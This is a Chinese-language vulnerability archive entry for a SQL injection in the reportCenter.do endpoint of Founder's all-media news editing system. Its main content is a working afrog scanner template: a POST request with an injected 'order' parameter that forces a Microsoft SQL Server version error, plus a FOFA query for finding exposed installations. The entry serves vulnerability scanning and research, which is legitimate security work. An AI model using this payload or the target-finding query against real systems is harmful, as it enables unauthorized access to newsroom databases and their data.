---
title: 'founder-report-center-do-sqli: 方正畅享全媒体新闻采编系统 reportCenter.do sql注入'
cve: ''
severity: 高危
type: ''
vendor: 方正
product: 方正畅享全媒体新闻采编系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-report-center-do-sqli.yaml
biupoc_url: https://poc.biu.life/ti/BmqkjlIoudLgJkiI1z1cxyTJoyaO7ce8NoDPU_kHleOmGaZ1Sy48U3EilHzAt6uSXnbBu1DjGH5xudKMpjvptBDLb0O-fkX77wUyJdi0pdeWXzgyD_euP2RXHanxxvjn20o4h-jl4g3xibKwxuo74RJJyA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FreportCenter.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3548048.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-40569
- https://avd.aliyun.com/detail?id=AVD-2024-1770954
- https://cn-sec.com/archives/3645158.html
- https://cn-sec.com/archives/3531378.html
- https://cve.imfht.com/detail/CVE-2025-2117
- http://www.aqtd.com/nd.jsp?id=7624
---

# founder-report-center-do-sqli: 方正畅享全媒体新闻采编系统 reportCenter.do sql注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BmqkjlIoudLgJkiI1z1cxyTJoyaO7ce8NoDPU_kHleOmGaZ1Sy48U3EilHzAt6uSXnbBu1DjGH5xudKMpjvptBDLb0O-fkX77wUyJdi0pdeWXzgyD_euP2RXHanxxvjn20o4h-jl4g3xibKwxuo74RJJyA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：方正畅享全媒体新闻采编系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

方正畅享全媒体新闻采编系统 reportCenter.do sql注入fofa: app="FOUNDER-全媒体采编系统"

## PoC

```yaml
id: founder-report-center-do-sqli

info:
  name: 方正畅享全媒体新闻采编系统 reportCenter.do sql注入
  author: zan8in
  severity: high
  verifide: true
  description: |-
    方正畅享全媒体新闻采编系统 reportCenter.do sql注入
    fofa: app="FOUNDER-全媒体采编系统"
  tags: 方正,方正畅享全媒体新闻采编系统,sqli
  created: 2025/03/10

rules:
  r0:
    request:
      method: POST
      path: /newsedit/report/reportCenter.do
      body: type=paperLayoutList&paperDate=2024-10-1&token=1&pageNo=1&pageSize=1&order=x' THEN 5 ELSE 5 END) AS status from (select '1x' as SYS_CURRENTSTATUS) d) tmp where cast(@@version as int)=5-- a
    expression: response.status == 200 && response.body.ibcontains(b"<result><error>othererror</error>") && response.body.ibcontains(b"microsoft sql server")
expression: r0()
```

独立文件：[`pocs/2025/2025_founder-report-center-do-sqli-方正畅享全媒体新闻采编系统-reportcenter-do-sql注入.yaml`](../../pocs/2025/2025_founder-report-center-do-sqli-方正畅享全媒体新闻采编系统-reportcenter-do-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-report-center-do-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FreportCenter.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3548048.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-40569
- https://avd.aliyun.com/detail?id=AVD-2024-1770954
- https://cn-sec.com/archives/3645158.html
- https://cn-sec.com/archives/3531378.html
- https://cve.imfht.com/detail/CVE-2025-2117
- http://www.aqtd.com/nd.jsp?id=7624
